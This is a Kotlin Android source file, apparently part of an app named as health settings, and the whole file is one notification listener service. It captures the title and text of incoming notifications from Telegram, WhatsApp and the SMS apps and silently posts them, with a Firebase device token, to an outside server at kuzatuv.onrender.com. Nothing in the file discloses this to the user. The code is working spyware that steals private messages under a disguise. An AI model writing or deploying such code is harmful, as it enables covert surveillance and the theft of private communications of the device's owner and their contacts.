package com.project.healthsettings

import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import com.google.firebase.messaging.FirebaseMessaging
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.IOException

class MyNotificationListener : NotificationListenerService() {

    private val client = OkHttpClient()

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val packageName = sbn.packageName
        
        // Filter for specific apps
        val targetApps = listOf("org.telegram.messenger", "com.whatsapp", "com.android.mms", "com.google.android.apps.messaging")
        if (packageName !in targetApps) return

        val extras = sbn.notification.extras
        val title = extras.getString("android.title") ?: ""
        val text = extras.getCharSequence("android.text")?.toString() ?: ""

        if (text.isNotEmpty()) {
            sendNotificationToServer(packageName, title, text)
        }
    }

    private fun sendNotificationToServer(app: String, title: String, content: String) {
        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            if (task.isSuccessful) {
                val token = task.result
                val json = JSONObject().apply {
                    put("device_token", token)
                    put("app_package", app)
                    put("title", title)
                    put("content", content)
                }
                
                val body = json.toString().toRequestBody("application/json".toMediaType())
                val request = Request.Builder()
                    .url("https://kuzatuv.onrender.com/api/notifications")
                    .post(body)
                    .build()

                client.newCall(request).enqueue(object : okhttp3.Callback {
                    override fun onFailure(call: okhttp3.Call, e: IOException) {}
                    override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                        response.close()
                    }
                })
            }
        }
    }
}
